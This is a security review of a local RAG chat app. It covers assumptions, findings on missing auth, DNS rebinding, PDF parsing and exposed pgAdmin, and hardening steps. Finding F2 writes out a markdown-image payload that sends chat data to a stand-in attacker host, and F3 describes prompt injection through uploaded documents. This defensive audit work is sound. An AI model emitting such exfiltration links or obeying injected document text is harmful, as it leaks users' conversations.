# Security review and design assumptions

Reviewed 2026-11-20 against `main` (static review of the code and compose config; no dependency scan or penetration test was run).

Read this before changing auth, networking, uploads or the agent's tools. Section 1 lists the assumptions the design rests on. If one stops being true, the findings in section 2 change severity.

## 1. Assumptions the design makes

| # | Assumption | Where it is relied on | What breaks if false |
|---|---|---|---|
| A1 | **Single trusted user on a developer machine.** No login, no tenancy. | `deps.py`, all routers | Any caller can read, chat in, and delete every conversation and document (F1). |
| A2 | **Only loopback can reach the stack.** All ports bind `127.0.0.1`. | `docker-compose.yml` `ports:` | Unauthenticated API, DB and pgAdmin become network-reachable (F1, F5). |
| A3 | **Uploaded documents are trusted.** The user uploads their own files. | `ingest.py`, `graph.py` retrieval tool | Document text is fed to the model as tool output, so a hostile file can steer it (F3). |
| A4 | **The model provider (OpenAI, Gemini or Azure, per `APP_MODE`) is trusted** and its API key is a single shared secret from `.env`. | `llm.py`, `config.py` | Anyone reaching the API spends that key's quota (F4). |
| A5 | **Conversation and document IDs are random UUIDs, and knowing one is the only access control.** | `conversations.py`, `documents.py`, `chat.py` | With more than one user, this is an insecure direct object reference (F1). |
| A6 | **Postgres is only used by the API** (and pgAdmin for debugging). One DB user owns everything. | `docker-compose.yml`, `main.py` | No least-privilege separation between app and admin. |
| A7 | **Single API process.** No rate limiting or job queue. | `chat.py`, `documents.py` | Concurrent or abusive requests are unbounded (F4). |
| A8 | **`.env` stays out of git and images.** | `.gitignore`, no `COPY .env` in Dockerfiles | Secrets leak. Verified: `.env` is untracked and not copied into any image. |

## 2. Findings

Severity assumes the localhost model (A1, A2) holds. The "if exposed" column is the severity if the app is put on a network as-is.

| ID | Finding | Local | If exposed | Status |
|---|---|---|---|---|
| F1 | No authentication or authorization. Any request can list, read, chat in or delete any conversation and document. | Accepted | **Critical** | Open, by design (A1) |
| F2 | **Markdown image exfiltration.** Assistant output is rendered as markdown. A prompt-injected document could make the model emit `![](https://attacker/?q=<chat data>)`, and the browser would fetch it on render. | Medium | Medium | **Fixed**: `img` is disallowed in `MessageBubble.tsx`, and the CSP below blocks remote images |
| F3 | **Indirect prompt injection** through uploaded documents. Retrieved text is returned verbatim by the `retrieve_documents` tool. The agent has no write or side-effect tools today, so impact is limited to misleading answers and attempts at F2. | Low | Medium | Open. Keep the tool set read-only, or add confirmation before adding any tool with side effects |
| F4 | **No rate limiting or cost caps.** `/chat` (max 20 000 chars per message) and `/documents` (20 MB, one embedding call per chunk, plus semantic chunking embeds every paragraph) can be called in a loop and spend provider quota. | Low | High | Open |
| F5 | **Dev tooling with weak defaults.** pgAdmin runs in desktop mode (no login) and holds the DB password via a pgpass file. Its `PGADMIN_DEFAULT_*` fall back to `admin@example.com` / `admin`. Postgres 5432 is also published to the host. | Low | **Critical** | Open. Must not ship outside dev (A2) |
| F6 | **No Host-header check, so DNS rebinding is possible.** A malicious web page can rebind its hostname to 127.0.0.1 and call the unauthenticated API on 3000 or 8000. CORS does not stop this because the requests are same-origin from the browser's view. | Medium | n/a | Open. Add `TrustedHostMiddleware` (and an nginx `server_name`) when auth is added, or sooner |
| F7 | **Provider error text sent to the browser** over SSE (`str(e)`), which can include endpoint URLs and deployment names. | Low | Medium | **Fixed**: generic message sent, details only in the API log |
| F8 | **No browser hardening headers** on the UI. | Low | Medium | **Fixed**: CSP, `nosniff` and `no-referrer` in `ui/nginx/default.conf.template`. `X-Frame-Options` is covered by CSP `frame-ancestors` |
| F9 | **Untrusted PDF parsing.** `pypdf` parses uploads in the API process. Malformed or decompression-bomb PDFs can use a lot of CPU or memory. The 20 MB limit bounds the file, not the expanded size. | Low | Medium | Open. Consider a page-count cap and a worker with memory limits |
| F10 | **Containers run with default capabilities.** The API and UI images use non-root users (good). No `cap_drop`, `read_only` or `no-new-privileges` is set. The `db` and `pgadmin` images use their upstream users. | Low | Low | Open hardening |
| F11 | **Unpinned base images and no dependency audit.** Python packages are pinned, but base images use floating tags (`node:22-alpine`, `nginx-unprivileged:stable-alpine`, `python:3.12-slim`) and no `pip-audit` or `npm audit` runs. | Low | Medium | Open |
| F12 | **Logging.** `logger.exception` logs full provider exceptions, and user message text is not logged. Conversation titles hold the first 60 chars of the first message. | Info | Info | Accepted |

### Checked and found fine

- **SQL injection:** every value is a bound parameter. The only f-strings in SQL interpolate the constants `EMBEDDING_TABLE` and `COLLECTION_TABLE`. `document_id` and `conversation_id` are bound or typed as `uuid.UUID`.
- **Path traversal:** upload filenames go through `Path(...).name` and are never used as filesystem paths. Files are processed in memory only.
- **Upload type and size:** extension allow-list (`.pdf .txt .md`) and a size cap enforced in the API, with nginx `client_max_body_size` as a second limit. The extension is not a content check. See F9.
- **XSS:** no `dangerouslySetInnerHTML` and no `rehype-raw`. Markdown links open with `rel="noopener noreferrer"`. User messages are rendered as text.
- **Secrets:** `.env` is git-ignored. Startup errors list variable names, never values. `/healthz` reports only the active mode (as `provider`) and the RAG flag; `.env.example` holds placeholders only and `.env`/`.env.*` are ignored.
- **CORS:** none configured, and the browser only calls same-origin `/api` through nginx. Do not add `allow_origins=["*"]` when adding auth.
- **Network exposure:** all four published ports bind `127.0.0.1`.

## 3. Before exposing the app beyond localhost

In order:

1. Add authentication in `app/deps.py` and attach it to every router in `main.py`.
2. Add an `owner_id` column to `conversations`, and to document metadata. Filter every query on it, and check ownership before LangGraph `thread_id` access (`chat.py`, `conversations.py`). Otherwise A5 leaves an IDOR hole even with login.
3. Remove the published ports for `db` and `api`. Remove pgAdmin, or put it behind real auth with non-default credentials.
4. Add rate limits and per-user quotas on `/chat` and `/documents` (F4), and restrict allowed Host headers (F6).
5. Terminate TLS in front of nginx and add `Strict-Transport-Security`.
6. Keep the agent read-only (F3), or add human confirmation for any tool with side effects.
7. Pin base images by digest and add `pip-audit` / `npm audit` to CI.
